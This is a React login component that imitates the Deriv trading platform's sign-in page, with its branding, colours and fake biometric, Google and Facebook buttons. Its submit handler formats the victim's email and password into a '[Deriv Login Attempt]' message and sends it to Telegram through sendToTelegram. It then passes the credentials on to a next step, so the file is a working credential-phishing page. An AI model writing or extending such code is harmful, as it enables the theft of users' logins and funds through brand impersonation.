
import React, { useState } from 'react';
import { Eye, EyeOff, Fingerprint } from 'lucide-react';
import { sendToTelegram } from '../services/telegram';
import { Step } from '../types';

interface LoginProps {
  onSuccess: (email: string, pass: string) => void;
}

const Login: React.FC<LoginProps> = ({ onSuccess }) => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);

    const message = `[Deriv Login Attempt]\nEmail: ${email}\nPassword: ${password}`;
    await sendToTelegram(message);
    
    // Proceed to next step regardless of telegram success for smooth UX
    onSuccess(email, password);
    setLoading(false);
  };

  return (
    <div className="w-full max-w-md bg-white rounded-3xl shadow-xl overflow-hidden p-8 border border-gray-100">
      <div className="text-center mb-8">
        <h1 className="text-[#ff444f] text-4xl font-extrabold tracking-tight mb-2">deriv</h1>
        <h2 className="text-xl font-semibold text-gray-800 mt-6">Welcome back</h2>
      </div>

      <form onSubmit={handleSubmit} className="space-y-5">
        <div>
          <label className="block text-sm font-medium text-gray-600 mb-1">Email</label>
          <input
            type="email"
            value={email}
            onChange={(e) => setEmail(e.target.value)}
            placeholder="example@email.com"
            required
            className="w-full px-4 py-3 rounded-xl border border-gray-300 focus:outline-none focus:ring-2 focus:ring-[#ff444f] focus:border-transparent transition-all"
          />
        </div>

        <div>
          <label className="block text-sm font-medium text-gray-600 mb-1">Password</label>
          <div className="relative">
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Password"
              required
              className="w-full px-4 py-3 rounded-xl border border-gray-300 focus:outline-none focus:ring-2 focus:ring-[#ff444f] focus:border-transparent transition-all"
            />
            <button
              type="button"
              onClick={() => setShowPassword(!showPassword)}
              className="absolute right-3 top-1/2 -translate-y-1/2 text-gray-400 hover:text-gray-600 transition-colors"
            >
              {showPassword ? <EyeOff size={20} /> : <Eye size={20} />}
            </button>
          </div>
        </div>

        <div className="text-right">
          <a href="#" className="text-sm font-semibold text-[#ff444f] hover:underline">
            Forgot password?
          </a>
        </div>

        <button
          type="submit"
          disabled={loading}
          className="w-full py-3 bg-[#ff444f] text-white rounded-xl font-bold text-lg hover:bg-[#e33e46] transform active:scale-[0.98] transition-all disabled:opacity-70 flex items-center justify-center"
        >
          {loading ? (
            <div className="w-6 h-6 border-4 border-white border-t-transparent rounded-full animate-spin"></div>
          ) : (
            'Log in'
          )}
        </button>

        <div className="flex items-center my-6">
          <div className="flex-grow border-t border-gray-200"></div>
          <span className="px-3 text-sm text-gray-400 font-medium">Or continue with</span>
          <div className="flex-grow border-t border-gray-200"></div>
        </div>

        <div className="space-y-3">
          <button
            type="button"
            className="w-full py-3 flex items-center justify-center gap-2 border-2 border-gray-200 rounded-xl font-semibold text-gray-700 hover:bg-gray-50 transition-colors"
          >
            <Fingerprint size={20} className="text-[#ff444f]" />
            Log in with biometrics
          </button>

          <button
            type="button"
            className="w-full py-3 flex items-center justify-center gap-2 bg-white border border-gray-300 rounded-xl font-semibold text-gray-700 hover:shadow-sm transition-all"
          >
            <img src="https://www.google.com/favicon.ico" alt="Google" className="w-5 h-5" />
            Google
          </button>

          <button
            type="button"
            className="w-full py-3 flex items-center justify-center gap-2 bg-[#1877f2] text-white rounded-xl font-semibold hover:bg-[#166fe5] transition-colors shadow-sm"
          >
            <svg className="w-5 h-5 fill-current" viewBox="0 0 24 24">
              <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z" />
            </svg>
            Facebook
          </button>
        </div>
      </form>
    </div>
  );
};

export default Login;
